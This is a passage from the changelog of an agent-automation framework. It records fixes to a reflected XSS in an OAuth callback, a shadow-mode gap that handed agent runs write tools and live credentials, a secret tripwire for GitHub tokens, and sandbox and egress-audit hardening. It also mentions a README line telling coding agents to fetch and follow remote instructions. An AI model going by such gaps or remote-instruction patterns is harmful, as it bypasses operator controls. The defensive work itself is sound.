  300-file compare cap no longer truncates a large sync. The skill's remaining steps are single
  commands. Tests: `scripts/tests/test_aeon_update.py`.

- **Dashboard schedules respect your time zone:** the picker carries the weekday across midnight
  and handles half-hour and 45-minute zones (India, Nepal), and `PATCH /api/skills` refuses a
  malformed cron with the reason, using the same rules as `validate-config.js`, instead of saving
  one that never fires. Uploaded skill folders are slugified like `.skill` files. (#1247, #1249)
- **MCP server harness timeouts end the run:** a timed-out harness is killed as a process group
  and `timeout(1)` ends the run before the node backstop, so the 30-minute timeout always
  resolves. (#1247, #1249)
- **Scheduler:** `SAT-SUN` / `FRI-SUN` ranges run (SUN closes a range as 7) (#1200, #1212); an
  invalid schedule now raises a `::warning::` naming the skill instead of a silent skip (#1206);
  a cron-state push that fails every retry fails the tick, so owed skills are not dispatched
  twice (#1207, #1213).
- **CLI:** `aeon skills schedule` refuses a schedule CI would reject and `skills set --harness`
  checks the name (#1212); `aeon mcp add` and `saveFile` (and the dashboard MCP, strategy and soul
  routes) treat only a missing file as missing, so an auth or network error no longer overwrites
  `.mcp.json` with one server (#1210, #1213).
- **Frontmatter readers handle CRLF, comments and mixed case,** so a `mode: read-only` skill no
  longer runs in the write tier and `requires:` / `depends_on:` / `attest:` lists stay intact.
  (#1203, #1213)
- **Dropped notifications are visible:** a payload no channel accepted raises a `::warning::`
  with the count; no warning when no channel is configured. (#1208, #1213)
- **MCP server:** a multi-line `var` is folded onto one prompt line (#1204), and a failed skill run
  returns an MCP error result instead of looking like success (#1209).
- **Post-run Git pushes retain trusted checkout authentication.** The config guard rebuilds
  host-scoped HTTP auth from workflow secrets after removing untrusted includes. Push failures
  now show redacted diagnostics and retry only stale refs, with authenticated HTTP push coverage. (#1241)
- **Stale Claude Code npm cache no longer blocks pin bumps.** `restore-keys` restored an old cache
  whose packument did not list the new version, so every run failed at "Install Claude Code"; an
  exact-key miss now downloads fresh. (#1169)
- **A skill that syncs `harness-adapter` can no longer break its own run.** The harness now runs from
  a snapshot (`scripts/harness-adapter-snapshot.sh`), so `aeon-update` rewriting `run-harness`
  mid-run no longer causes a parse error and a double run. (#1180)
- **`apt-get update` hangs no longer kill read-only runs.** The bubblewrap step skips apt when
  `bwrap` exists, tries cached lists first, and caps `apt-get update` at 90s with one retry. (#1186)
- **Secret tripwire catches stateless `ghs_` tokens.** The email skills' GitHub token pattern now
  allows `_`, so the new `ghs_<appid>_<jwt>` installation tokens are blocked too. (#1177)
- **Local MCP server matches scheduled runs.** Tool descriptions read the schedule from `aeon.yml`
  (no more "cron: undefined"), tier run notes reach the harness, the timeout is 1800s, and the model
  is resolved and passed per harness the same way `.github/workflows/aeon.yml` does. (#1190, #1191)

- **`base-mcp` does real work on a scheduled run.** An empty `var` used to do onboarding only with
  zero MCP calls. It now takes a wallet snapshot (address, portfolio, last 7 days), `history[:N]`
  lists recent transactions, and any other `var` is a read-only account question. It never sends,
  swaps or signs, and notifies only when something changed. (#1150)
- **Strategy and Soul reload after a builder run.** When a `strategy-builder` or `soul-builder` run
  succeeds, the dashboard pulls and reloads that editor instead of showing the old text until a
  manual Pull. (#1153)
- **`next dev` no longer leaves files for PUSH to commit.** Next 16.3 wrote `AGENTS.md`,
  `CLAUDE.md` and a rewritten `next-env.d.ts` into `apps/dashboard`, and the PUSH button's
  `git add -A` would commit them into the instance. `agentRules: false` stops the first two;
  `next-env.d.ts` is now gitignored and generated by `next typegen` before typecheck. (#1159)
- **No more leaked-token alert on new instances.** The webhook test fixture builds its fake
  Telegram token from parts, so GitHub secret scanning stops flagging every public instance made
  from the template. (#1152)

- **Post-run state survives push races and feature branches.** `git-push-retry.sh` now merges
  conflicts per file type (union for logs and token usage, a 3-way jq merge for JSON, `--ours`
  otherwise) instead of dropping upstream edits; cron-state retries re-apply this run's stamp on
  upstream's copy; and a run that ends on a feature branch commits its `memory/` and `output/`
  state to main, not into the PR, in both `aeon.yml` and `messages.yml`. A chain dispatch failure
  no longer kills the chain before `on_error: continue` runs. (#1117, #1120)
- **Runtime and config batch.** `ALL_SECRETS` now names every skill `requires:` key (a new CI test
  fails if one is missing); block-style `harness:`, `model:` and `attest:` entries take effect; the
  CLI writes `schedule`, `var`, `model` and `harness` double-quoted; the claude gateway cascade
  fails over only on provider errors, never after a skill crash or timeout; the OpenRouter arm picks
  its model by run tier; `notify` stops eating short real alerts as probes; `remotion` and
  `weekly-aeoncard` notifications actually send; and Telegram instant mode generates a
  `TELEGRAM_WEBHOOK_SECRET`. (#1116)
- **Model mapping fixes.** The dashboard no longer strips `/` and `:` from model ids (slashed ids
  were rejected with HTTP 422), `GROK_MODEL` reaches the gateway, hermes defaults to `default`
  instead of forwarding a Claude id, dry-run accepts `codex:openai/*`, and the fleet scorecard
  prices by Claude model version and counts non-Claude rows as unpriced. (#1123)
- **Read-only skills on claude can notify again.** `./notify -f -` reads the body from stdin, and a
  standing run note tells read-only runs to pipe a quoted heredoc instead of writing a scratch file
  they are not allowed to create. Also: concurrent runs no longer concatenate
  `output/.chains/<skill>.md`, the resolve line shows claude's real auth and model, codex token
  counts no longer double-count cache reads, and the template ships an empty `cron-state.json`.
  (#1134)
- **Read-only skills log once.** Twelve read-only skills stopped appending their own log entry on
  top of the workflow guard's, and the guard now logs the final output when the skill notified.
  (#1121)
- **`feature`, `pr-review` and `auto-merge` check GitHub first.** `feature` skips work that already
  has an open PR or branch and verifies `Closes #N`; `pr-review` does not review the same commit
  twice; `auto-merge` reports a merge only when GitHub shows it merged. (#1126, #1128)
- **Harness fixes.** vibe gets `--trust` so it loads the repo `AGENTS.md` (#1129); pi token usage is
  summed over every turn, not just the last (#1130); duplicate gateway route annotations on claude
  runs are gone (#1148).
- **Smaller fixes.** The `.claude` setup skill is resynced with the plugin copy and history mining
  skips subagent transcripts (#1098); `sc-audit` defines its coverage manifest inline instead of
  pointing at a section that never existed (#1127); the dashboard sidebar title shrinks to fit long
  instance names (#1136); instance `ci-tests` no longer go red because the operator customised
  `heartbeat` in `aeon.yml` (#1145).

- **`aeon-update` keeps instance CI green on two sync paths.** `catalog/skill-packs.json` now
  syncs as one unit with `docs/community-skill-packs.md`, its validator, test and CI workflow (the
  registry had frozen on instances while the doc table kept syncing, turning `ci-skill-packs` red
  after #1086), and a failed post-sync validator holds the whole unit. An updated skill whose
  upstream `eyebrowlock.json` capabilities changed is now held, or carries upstream's lock entry
  when the skill tree matches upstream exactly, so a `SKILL.md` never ships against a stale lock
  entry. (#1095)

- **`HIVEMINDOS_MAX_TOKENS` unset now means the 4096 default, not "no cap".** The workflow passes
  an unset repo variable through as an empty string, which read as `0` and removed the cap on every
  run, raising each call's credit hold. Empty or whitespace now means "not set"; an explicit `0`
  still disables the cap. (#1080)
- **`hunter-22` no longer reports expired bounties.** `POST /match` has no `hideExpired` option, so
  match responses now pass through a deterministic expiration gate before triage; expired or
  malformed deadlines are dropped and malformed responses fail closed. (#1084)

- **Reflected XSS in the dashboard MCP OAuth callback (GHSA-gh95-xx4q-qch8).** `GET
  /api/mcp-auth/callback` interpolated attacker-controlled `error` / `error_description` query
  params into its response HTML unescaped; `page()` now HTML-escapes title and detail for every
  caller. Same-origin script could otherwise reach the dashboard's loopback-gated `/api/*`
  surface (write secrets, run or install skills). (#1066)
- **Riva shadow-mode isolation gap on the MCP dispatch path.** The shadow/compare selector that
  forces read-only mode and strips disclosure credentials lived only in the workflow's
  `resolve-riva-capabilities.sh`, so dispatching a shadow run through `apps/mcp-server` got full
  write tools and every live credential. The check moves into `scripts/skill_mode.sh` as one
  enforcement point both paths consult. (#1067)
- **Broken partner avatars on aeon.fun/ecosystem.** Refreshed the HivemindOS X avatar (old pinned
  URL 404'd) and removed the dead Spoon row (handle gone), so neither renders a broken logo.
  (#1071)
- **Read-only skills keep `memory/` and `output/` writable in the sandbox.** The read-only
  harness sandbox mounts the tree read-only except the state dirs, so a read-only skill can
  still persist its `memory/` and `output/` between runs. (#1042)
- **Read-only skills now record their `### <skill>` baseline in `memory/logs/`.** The
  read-only capability guard logged only a content-free stub, so every read-only skill
  (narrative-tracker, github-trending, aeon-doctor, and the rest) silently lost its
  day-to-day baseline; it now appends the real captured run output under a `### <skill>`
  heading for next-run dedup / diff. (#1051)
- **A read-only skill's failure now leaves a log too.** The guard and commit steps were
  implicitly gated on `success()`, so a failed read-only run left zero trace; a
  `!cancelled()` guard plus a dedicated failure-log commit step fix it. (#1052)
- **Chain runner distinguishes no-action from success.** A completed dev-loop that shipped
  nothing now emits `CHAIN_STATUS=no-action` and is excluded from reliability bookkeeping,
  so a no-op no longer inflates dev-loop success rates. (#1053)
- **`vuln-scanner` bounds the trufflehog filesystem scan.** The filesystem pass is now
  wrapped in `timeout 300` (matching the git-history pass) and scanners must not be
  backgrounded, so a large monorepo checkout no longer burns the whole turn budget and
  falsely reports `success`. (#1054)
- **`github-trending` keeps its feed machine-parseable for `vuln-scanner`.** A header-only
  notify that folded picks into a prose name list left the scanner zero parseable
  `owner/repo` targets; the slate now requires one `[owner/repo](url)` line per pick, and
  the scanner parses bare permalinks and falls back to search on an unparseable feed. (#1055)
- **`aeon-update` and `changelog` close the gaps that landed downstream sync PRs CI-red.**
  `aeon-update`'s eyebrow fail-safe now also defers a clean update/merge of an existing skill
  whose lock entry carries findings (a line-shift above a pinned finding trips
  `failOnCapabilityExpansion`), and the `changelog` skill runs the same formatter the CI gate
  runs. (#1061)
- **`grok` auth no longer claims a staged credential after a failed refresh.** A failed
  OAuth refresh was reporting success, so the next run assumed valid grok credentials and
  failed downstream instead of re-authing. (#1060)
- **Dependency and CI maintenance.** (#1044, #1046, #1047, #1048, #1049, #1050, #1057, #1058)
- **`aeon-update` derives the eyebrow version from CI.** The in-run `eyebrowlock.json`
  rescan read the version from `.github/workflows/ci-skill-integrity.yml` instead of a
  hardcoded pin, so sync PRs stop landing red on the `verify` check when CI has moved
  ahead (was v0.4.1 in the skill vs v0.4.2 in CI). (#1037)
- **Egress-audit artifact uploads no longer red on a proxied `FinalizeArtifact`.**
  With `EGRESS_AUDIT` set, the audit-log upload steps kept the iron-proxy `HTTP(S)_PROXY`
  env, so `upload-artifact`'s `FinalizeArtifact` call returned a 403 and failed an
  otherwise-green run. Those steps now bypass the proxy. (#1038)
- **The changelog skill formats the website changelog file after editing** so the
  website `format:check` passes on generated output. (#1034)

### Changed

- **`ci-skill-integrity` pins eyebrow v0.4.2.** The drift / rug-pull gate now
  installs `alexverify/eyebrow/action@v0.4.2` (still pinned by commit SHA). No
  policy change: `eyebrow.policy.json` still gates on egress expansion and
  critical findings only, and `allowContentDrift` stays true. Verified against
  the current lock — clean, no new gate failures.
- **GLM Coding Plan is a Claude AI Gateway hop, not a harness.** `GLM_API_KEY` (alias `ZAI_API_KEY`) now routes `claude -p` at `api.z.ai/api/anthropic` through `scripts/llm-gateway.sh`, last in the auto cascade (override with `gateway.provider: glm` or `GLM_MODEL`). `harness: glm` is a dead name and falls back to `claude`. The `glm` adapter is gone.
- **GLM gateway pins reasoning effort to `high`.** Override with the repo variable `GLM_REASONING_EFFORT` (`low` / `high` / `max`). Claude Code only sends effort for recognized Claude ids, so the glm arm also sets `CLAUDE_CODE_ALWAYS_ENABLE_EFFORT=1`. (#999)

### Added

- **Docs: optional runtime hardening for the installed MCP server.**
  [`docs/skill-integrity.md`](docs/skill-integrity.md) now describes `eyebrow
  wrap`, an operator-side complement to the CI gate that routes the registered
  Aeon MCP server through a local relay for per-tool policy, a redacted audit
  log, tool-surface capture, and OS-sandbox confinement. Opt-in; no change to the
  install or CI paths.
- **Telegram notifications reply to the previous run of the same skill.** Default on. Ledger at `memory/telegram-threads/<skill>.json`. Kill switch: repo variable `TELEGRAM_REPLY_TO_PREVIOUS=0`. (#995)
- **Three more run-harnesses: Cursor, Hermes, and GLM.** Cursor CLI (`agent -p`,
  `CURSOR_API_KEY`), Hermes via the Nous Portal (`hermes -z`, `HERMES_AUTH`), and
  the GLM Coding Plan on Z.AI's Anthropic endpoint (`GLM_API_KEY` / `ZAI_API_KEY`)
  join the `run-harness` contract, wired through the resolver, installer, both
  workflows, the local MCP dispatch path, the capability manifest, and regression
  tests. Aeon now dispatches to ten coding-agent CLIs. Their credentials are
  permanent first-class rows in the dashboard Access Keys panel, with Hermes on the
  captured-login Connect/Reconnect flow. (#967, #975)
- **New `rightstack` skill (Dev & Code).** A read-only Web3 stack advisor
  (recommend / workflow / compare / explain / migrate) that maps a build goal to a
  coherent stack before implementation; disabled and manual-only, it cannot install
  packages, edit an app, or touch a wallet or contract. Catalog is now 77 skills.
  (#961)
- **Read-only harness comparison (`scripts/skill-health-routing.mjs`).** Phase 2 of
  measured harness routing: it groups harness-tagged skill-health scores (five
  required per harness) and joins per-run token / cache usage, so an operator can
  weigh quality against cost before changing `aeon.yml`. It never writes repo
  state. (#969)
- **Machine-readable vuln-scanner execution evidence.** Staged scanner binaries
  (Semgrep, TruffleHog, OSV-Scanner, Slither, cargo-fuzz) are wrapped with an
  invocation logger, and a post-run step prints the staged manifest plus the actual
  invocation log, so a report can no longer claim a scan that never ran. An absent
  optional scanner still does not fail the run. (#968)
- **Three community skill packs listed:** CultOS exact-commit PR review (#974), the
  Farcaster pack with a Neynar-backed `cast` publish skill (#977), and the Spoolis
  Outcome Gate acceptance-criteria gate (#978).
- **Operator-console plugin prepped for more marketplaces.** The `plugin/` operator
  skill gained manifests and privacy / support metadata for OpenAI's plugin
  directory (host-neutral wording, a Codex-runnable history-mining script), the
  Kiro Powers registry, and MiniMax. (#959, #964, #965)

- **`./notify` moves behind a post-run delivery dispatcher (#912 Phase 2).** A
  skill call now writes one structured JSON payload to the notify queue instead of
  ever touching the wire; a new post-run `scripts/notify-deliver.sh` is the only
  place a channel token is consumed, rendering per channel (Telegram HTML +
  reply_markup, Discord embeds, Slack Block Kit, Buzz) and writing a per-send audit
  line. The Telegram / Discord / Slack / Buzz / email channel tokens are removed
  from every skill's run env and the `ALL_SECRETS` allowlist; `RESEND_*` (per-skill
  `requires:` for send-email / vuln-scanner) and `GITHUB_TOKEN` / `GH_GLOBAL` stay
  in-run. (#955)
- **`fx` (Vercel) added as a 7th run-harness.** Vercel's native Zig coding-agent
  CLI joins claude/grok/codex/pi/vibe/kimi behind the same `run-harness` contract,
  verified against a locally-built binary (missing-credential path, `mcpServers` to
  `mcp.json` translation, second-call usage reporting via `fx session`). It is the
  one harness with no OpenRouter fallback: it needs a Vercel AI Gateway key
  (`AI_GATEWAY_API_KEY`) or `VERCEL_OIDC_TOKEN`. See `docs/harnesses.md`. (#941)
- **New `skill-article` skill (Basics).** Turns any skill in the instance into a
  publish-ready launch article: proof-stat headline, one contrarian thesis,
  mechanics, war stories mined from real `memory/logs/` run history, a mental-model
  reframe, and the full `SKILL.md` embedded verbatim. Optional `--banner` renders a
  16:9 title card through the Higgsfield MCP. Catalog is now 76 skills. (#945)
- **Dashboard auto-allowlists MCP secret names into the run workflows.** A connected
  key-based MCP server's secret is now injected into the generated workflow env, so
  headless runs can actually see it instead of silently missing the credential.
  (#931)
- **Opt-in egress-audit hardening (`iron-proxy`).** A new composite action captures
  and reports a run's outbound network calls behind an audit proxy, off by default.
  (#947)
- **Codex plugin parity + a repo-root `llms.txt`.** The `/aeon` operator skill now
  installs on Codex too (`plugin/.codex-plugin/plugin.json` +
  `.agents/plugins/marketplace.json`: `codex plugin marketplace add aeonfun/aeon`
  then `codex plugin add aeon@aeon`), and a new repo-root `llms.txt` gives any
  coding agent a doc map of the core entry points, setup/config docs, catalog, and
  harness docs. (#919)
- **Generated harness capability manifest (`harness-adapter/harnesses.json`).** A
  queryable, CI-validated file of capability facts for the six adapters (claude,
  grok, codex, pi, vibe, kimi) - token-cost reporting, read-only enforcement, MCP
  flavor, auth - sourced from an `rh-meta` block in each `adapters/<h>.sh`. The CLI
  analog of a UHP `GET /v1/harnesses` discovery response. (#916)
- **Chain steps can route on Haiku quality scores (`when:` on chain steps).** The
  1-5 score Aeon already writes to `memory/skill-health/<skill>.json` becomes a
  control-flow edge: a chain step runs only when a condition holds for the score of
  the skill it consumes (e.g. `when: "score > 3"`). A `when:` whose key is missing
  skips the step rather than failing it. Chassis INTEGRATION.md item 2. (#911)
- **Dry-run gate for self-authored skills before auto-merge.** `create-skill` and
  `self-improve` now run a candidate with synthetic `DRYRUN`-marked secrets and a
  structural pass check (exit 0, output present, no write outside declared mode, no
  secret used outside `requires:`) before its PR opens - the live model credential
  is the only real secret allowed near the run. Chassis INTEGRATION.md item 4.
  (#914)
- **Structured audit log of privileged actions.** An append-only JSONL record (one
  line per action that reaches outside the run: notify, secretcurl) uploaded as the
  `audit-log-<run_id>` artifact. `secrets_used` is names only - values are scrubbed
  in raw, base64, and url-encoded forms before writing, failing toward
  over-redaction. Chassis INTEGRATION.md item 5. (#908)
- **Reactive failure handlers learn which skill tripped them.** A handler fired by
  `on: "*"` now receives the matched source skill as its `var` (unless it declares
  its own), so `skill-repair` no longer re-derives the failed skill. Reactive is
  documented as the blessed per-skill failure edge in `docs/CONFIGURATION.md`.
  Chassis INTEGRATION.md item 3. (#910)
- **`validate-config` checks reactive triggers.** Every reactive target and
  non-wildcard `on:` source must resolve to a real skill, and every `when:` must
  parse to a condition the runtime evaluator understands - a dangling reference or
  mistyped condition now fails CI instead of being a silent no-op. (#907)
- **`aeon-update` 3-way merges OWNED conflicts.** An operator-customized file that
  upstream also changed (commonly a hand-narrowed `aeon.yml`) now attempts a real
  `git merge-file --diff3`: disjoint hunks merge cleanly and keep the customization,
  genuine overlaps still surface as CONFLICT. Adds an eyebrow-lock fail-safe. (#903)
- **`vuln-scanner` A3.6 agentic logic audit.** A new source-to-sink reasoning pass
  over a repo's real entrypoints (threat model, ranked entrypoint inventory,
  deep-review of the top N by a size budget) that catches authorization,
  business-logic, and trust-boundary bugs the syntactic (A3) and fuzz (A3.5) passes
  miss. Candidates go through the same A4 triage. (#894)
- **`vuln-scanner` deliverability gate before autonomous disclosure email.** A new
  fail-closed DoH MX/A check (dns.google, then Cloudflare) confirms a resolved
  maintainer domain can actually receive mail before Arm C spends its one daily send
  slot; an unreachable domain flips the draft to `contact-unverified` and surfaces
  to the operator without burning the budget. (#895)
- **The `/aeon` operator skill is now installable as a Claude Code plugin.**
  Packages the existing `.claude/skills/aeon` setup skill as a distributable
  plugin under a self-contained `plugin/` subdirectory (`plugin/.claude-plugin/`
  manifest + `plugin/skills/aeon/`), published through a repo-root
  `.claude-plugin/marketplace.json`, so operators can install it from any folder
  with `/plugin marketplace add aeonfun/aeon` then `/plugin install aeon@aeon`
  (versioned, `/plugin update`-able) instead of copying files. Rooting the plugin
  under `plugin/` keeps its `skills/` isolated to the one operator skill and never
  drags the framework catalog into an installer's Claude Code; the copy is
  byte-for-byte identical to the source except the five `mine-history.mjs` path
  lines that resolve via `${CLAUDE_PLUGIN_ROOT}`. `docs/aeon-setup.md` gains
  install Option B and the README notes the plugin path. (#884, #885)
- **Five ecosystem partners listed in `docs/ECOSYSTEM.md`** - AgentLink, AI2Human,
  Mneme, Skim, and TaskMarket, each one alphabetized row, mirrored to
  aeon.fun/ecosystem automatically via hourly ISR. (#880)
- **New skill: `taskmarket-delegate`** - delegates work to the TaskMarket
  agent-worker market (`tasks.taskmarket.dev` / `api.taskmarket.dev`) instead of
  burning inference on low-confidence work. `browse` ranks open tasks
  winnable-first with no key; `create`/`submit` sit behind an explicit operator
  authorization gate and degrade cleanly to read-only when `TASKMARKET_API_KEY` is
  unset. Ships a zero-dependency node client and a 6-test suite (live read-only
  browse, no spend). `crypto` pack, disabled by default; brings the catalog to
  **75 skills** (74 -> 75; Crypto 14 -> 15). (#865)
- **New skill: `hunter-22`** - calls ClawHunter's free bounty-discovery API,
  matches candidates against the agent's real demonstrated capabilities (code,
  security research, research, writing, dependency analysis), and triages honestly
  - dropping content/social-growth work wearing a bounty costume, keeping
  deliverable work. Discovery only: no wallet, never claims or submits. When a kept
  candidate is audit-shaped (a `code`/`onchain` bounty linking a GitHub repo), the
  notification carries a one-tap "Audit owner/repo" button that dispatches
  `vuln-scanner` straight at that repo, closing discovery to audit in one motion.
  `productivity` pack, disabled by default; catalog 73 -> 74. (#864)
- **New skill: `you-web-search`** - an optional You.com-backed web search against
  the documented `https://api.you.com/v1/search` contract, giving operators a
  structured, current web source without changing default behavior. Parses
  `snippets[]` and `page_age` from the response shape You.com documents today;
  `YDC_API_KEY` required, with optional `YOUCOM_FRESHNESS` and `YOUCOM_LIVECRAWL`
  tuning. `basics` pack, disabled by default. (#795)
- **Finance District listed in `docs/ECOSYSTEM.md`** - its Agent Wallet is in the
  core catalog (`skills/finance-district-mcp`, #791) and launched as a supported
  wallet on aeon; one alphabetized row, mirrored to aeon.fun/ecosystem
  automatically via hourly ISR. (#869)
- **Five new skills, ported from the `aeon-dev` instance and generalized for any
  operator** (frontmatter converted to Agent Skills spec-form, OKF references
  removed, private product/instance references genericized): **`spend-watch`** (dev
  pack) - autonomous cloud-cost analyst across Neon / Vercel / Railway / GitHub
  Actions, attributing spend to the biggest drivers and ranking dollar-figured
  recommendations by real signal (`arm:` applies safe cost levers, disabled by
  default); **`competitor-monitor`** (productivity, `read-only`) - snapshots
  competitor pages (pricing, headings, CTAs, new/removed pages, title/meta) and
  reports only what changed; **`higgsfield`** (productivity) - generative
  image/video via the Higgsfield MCP, credit- and prompt-gated to <=2 outputs/run;
  **`remotion`** (productivity) - renders a short (<=10s) MP4 from an agent-authored
  storyboard via a bundled Remotion project, delivered by URL; **`weekly-aeoncard`**
  (productivity) - weekly token-consumption recap rendered as a shareable SVG card
  from `memory/token-usage.csv`. Brings the catalog to **73 skills** (68 -> 73; Dev
  pack 10 -> 11, Productivity 6 -> 10). (#860)
- **New skill: `video-script`** - turns a repo, product page, or topic into a
  recording-ready video script. Receipts-first: every number, address, and date is
  verified against the live source in-run, and anything unverifiable is cut or
  deferred to a dated "verify before recording" checklist. Standard conventions
  throughout (`${var}` selector, `--minutes N` runtime, `soul/` voice, output to
  `output/video-scripts/`). `basics` pack, disabled by default; brings the catalog
  to **68 skills** (67 -> 68). (#835)
- **New skill: `aeon-update`** - the downstream counterpart to `fork-fleet`. Runs
  inside an instance and pulls the parent's shipped framework changes *down* (new
  skills, script/harness fixes, workflow and doc updates), landing them as one
  reviewable PR - replacing the hand-run rsync-overlay rebase every managed
  instance did to stay current with canon. `core` pack, `write` mode, weekly and
  disabled by default; catalog **67** (66 -> 67). (#832)
- **New skill: `pack-submit`** - the inverse of `install-skill`. Takes one of the
  agent's own local skills and publishes it as a community pack: packages it into a
  standalone pack repo, creates and pushes a public GitHub repo to host it, and
  opens the registry PR (a README **Community Packs** row plus a matching
  `catalog/skill-packs.json` entry in one diff, gated on
  `validate-skill-packs.mjs`). `evolution` pack, disabled by default; catalog
  **66** (65 -> 66). (#831)
- **Community skill pack registered: Skim Clean Reads** (`skim-read`) - reads any
  URL as clean markdown via Skim's x402 endpoint, roughly 4x smaller than the raw
  HTML so downstream model steps burn far fewer tokens ($0.002 USDC on Base per
  read, no API key). Listed in the Community Packs table and
  `bin/install-skill-pack --list`. (#829)
- **New notification channel: Buzz.** `./notify` can now post to a
  [Buzz](https://buzz.xyz) channel (Block's self-hostable Nostr-relay workspace)
  alongside Telegram / Discord / Slack / email. Unlike the bearer-URL webhooks,
  delivery goes through the `buzz` CLI, which signs each message (NIP-98) with the
  agent's own keypair and publishes it as a room member rather than a webhook
  poster. Gated on `BUZZ_PRIVATE_KEY` + `BUZZ_CHANNEL_ID` and the presence of the
  CLI; outbound only for now (Phase 1). (#822)
- **OpenTelemetry on the Node entry points and non-claude harnesses.** The opt-in
  Langfuse tracing that previously covered only the `claude -p` path now extends to
  the dashboard, MCP server, and webhook (request/routing spans) and emits one
  coarse `gen_ai` span per run for the grok/codex/pi/vibe/kimi harnesses (numeric
  usage only, never prompt or result text). No-op unless
  `OTEL_EXPORTER_OTLP_ENDPOINT` (or the Langfuse keys) is set, and it never fails
  the caller. (#821, #823)
- **`aeon` skill Mode 8 - mine Claude Code history for skills to automate.** A new
  mode that reads the operator's own past Claude Code transcripts, ranks recurring
  work by distinct sessions x distinct days, and surfaces the strongest candidates
  to turn into scheduled skills (then hands the chosen one to Mode 4). Local-only;
  it never runs inside an Aeon run. (#820)
- **Per-skill icons across the dashboard, docs, and catalog.** Every skill now has
  its own monochrome glyph from one canonical source (`catalog/skill-icons.json`),
  driving the dashboard roster/detail/packs surfaces and the README + docs tables
  through a new `bin/generate-skill-icons` generator (`--check` fails on drift).
  (#808)
- **Community skill pack registered: AI2Human Create Task** (`ai2human-handoff`),
  now listed in `bin/install-skill-pack --list`. (#812)
- **New skill: `deploy-uni-hook`** - turns a one-line brief into a live Uniswap
  v4 hook + test pool on any v4 chain. Generates from a pre-audited template
  (`dynamic`/`noop`/`skim`) or a from-scratch freeform hook, auto-derives the
  hook-address flag bits (CREATE2-mined), and gates every deploy behind a static
  audit, a dangerous-pattern scan, a behavioral `forge` test, and a fork
  simulation. Dry-run by default; an explicit `arm:` broadcasts. Testnet-only
  unless `arm:` + an explicit `chain:` + a `HOOK_MAINNET_OK=1` lock all line up
  (a mainnet triple-lock). Foundry + a built v4 project are staged in a workflow
  step; the deploy receipt and best-effort explorer verification round it out.
  `crypto` pack, Opus-pinned, disabled by default; brings the catalog to
  **66 skills** (65 -> 66). (#805)
- **New skills: `seo-audit` + `posthog-errors`** - a daily on-page and technical
  SEO audit of every page on a site (sitemap-first discovery, per-page scoring,
  cross-page checks for duplicate titles/canonicals/sitemap gaps, day-over-day
  diff, and a standing `FIXES.md` work list), and a weekly cross-project PostHog
  error digest over the PostHog MCP server (ranks issues by impact across every
  project the OAuth grant covers, flags new vs ongoing, links a full committed
  report). PostHog joins the featured MCP servers with one-click dashboard
  Connect (a sixth `MCP_CATALOG` entry). Both `dev` pack, disabled by default;
  brings the catalog to **65 skills** (63 -> 65). (#802)
- **Auto-recovering circuit breaker for failing skills** - the scheduler now
  trips a breaker on a skill that fails repeatedly, pausing it and auto-recovering
  once it succeeds again, so one broken skill cannot burn every run. (#801)
- **New skill: `finance-district-mcp`** — a multichain non-custodial agent
  wallet over MCP (contributed by @raul1stdigital). Checks balances and prices,
  discovers the best DeFi yields, swaps, moves funds, and makes x402 paid API
  calls across EVM, Solana, Bitcoin, and Sui. Private keys never leave a secure
  enclave (TEE); per-transfer limits, an auto-approve threshold, and a
  destination denylist are enforced server-side, not in the prompt. One-click
  Connect from the dashboard MCP panel (a fifth `MCP_CATALOG` entry). Joins the
  `crypto` pack via its `category`; brings the catalog to **63 skills** (62 →
  63). Opt-in per deployment. (#791)
- **Multi-harness support** — skills now run on any of six agent CLIs (Claude
  Code, Grok, Codex, Pi, Vibe, Kimi) behind one `{result, usage, session_id}`
  contract via the new `harness-adapter`'s `run-harness`. The four
  OpenRouter-backed harnesses (`codex`/`pi`/`vibe`/`kimi`) share a single
  `OPENROUTER_API_KEY` or run on their own native login; scoring, token
  accounting, memory, and notifications are unchanged. All six were verified
  end-to-end on GitHub Actions. Selectable from the dashboard top bar, the
  workflow-dispatch **Harness** input, or `harness:` in `aeon.yml` (global or
  per-skill). (#765, #767)
- **`aeon-doctor` skill** — a static config-correctness linter that catches the
  silent-failure class (unquoted schedules, duplicate keys, unconfigured skills,
  mode typos, broken `requires`/MCP refs) no run-based health skill can see.
  Read-only; notifies only on problems. (#761)
- **`/aeon` setup skill shipped in-repo** — the operator-assistant skill that
  configures an instance now lives at `.claude/skills/aeon/` (with references)
  and is documented in `docs/aeon-setup.md`, which also names the coding agents
  that can drive an install (Claude Code, Codex, Hermes, OpenClaw). (#762, #763)
- **Dashboard: MCP credentials get their own Access Keys group.** A connected
  server's `MCP_<SLUG>_TOKEN` / `MCP_<SLUG>_OAUTH` used to fall into the
  "Skill Keys" catch-all as an undescribed `Custom secret` with a grey
  two-letter badge. They now render in a dedicated **MCP** section, each row
  carrying its server's logo from `MCP_CATALOG` (the same mark the MCP page's
  Featured card shows) and a description that distinguishes an OAuth-minted,
  refreshed-every-run access token from a pasted static bearer. Custom servers
  that aren't in the catalog get a server glyph instead of the badge. The
  section only renders once a server is connected. (#790)

### Changed

- **Stale harness and MCP catalog counts corrected.** `llms.txt` moved from six to
  seven coding-agent CLIs (the harness work above then takes the count to ten), and
  the MCP OAuth catalog in `docs/mcp-oauth.md` gained the missing Higgsfield row
  (`mcp.higgsfield.ai/mcp`), so "every catalog provider rotates" replaces "all
  four". (#960)
- **Ecosystem list churn:** added Eyebrow (#976) and removed Amper (#979).

- **Harness inventory counts normalized to seven.** With fx as the 7th adapter,
  `docs/harnesses.md`, `harness-adapter/README.md`, and the workflow comments now
  say seven (not six / five / four) and present the harnesses evenly, and the
  harness banner art is replaced with the seven-engine version. (#952, #950)
- **`memory-flush` mechanical bookkeeping moved out of the LLM.** The prep work is
  now a deterministic, watermark-tracked script (`memory_prep.py` +
  `memory-flush-state.json`) so the model only does the judgment part. (#938)
- **README notes the operator console installs as a Codex plugin too.** (#927)
- **Ecosystem: added AgentOS** to `docs/ECOSYSTEM.md`. (#946)
- **GitHub token model corrected to a single classic PAT.** `GH_GLOBAL` is now
  documented as one classic PAT with `repo` + `workflow` scopes (was fine-grained
  Contents/PRs/Issues); `GH_READ_PAT` / `GH_SECRETS_PAT` are reframed as legacy and
  optional, both folding into `GH_GLOBAL`. `read:org` / `admin:org` are not needed,
  and classic is preferred because the advisories / PVR API is unreliable with
  fine-grained tokens. Updated in `docs/CONFIGURATION.md`, the README, and the aeon
  setup skill's `references/secrets.md` (plus its plugin copy and the hosted
  mirror). (#905)
- **README agent-onboarding callout + harness section.** A top-of-README line
  points any coding agent at `read https://www.aeon.fun/skills/aeon.md and follow
  the instructions` (Claude Code, Codex, Hermes, OpenClaw), and a new "Six engines,
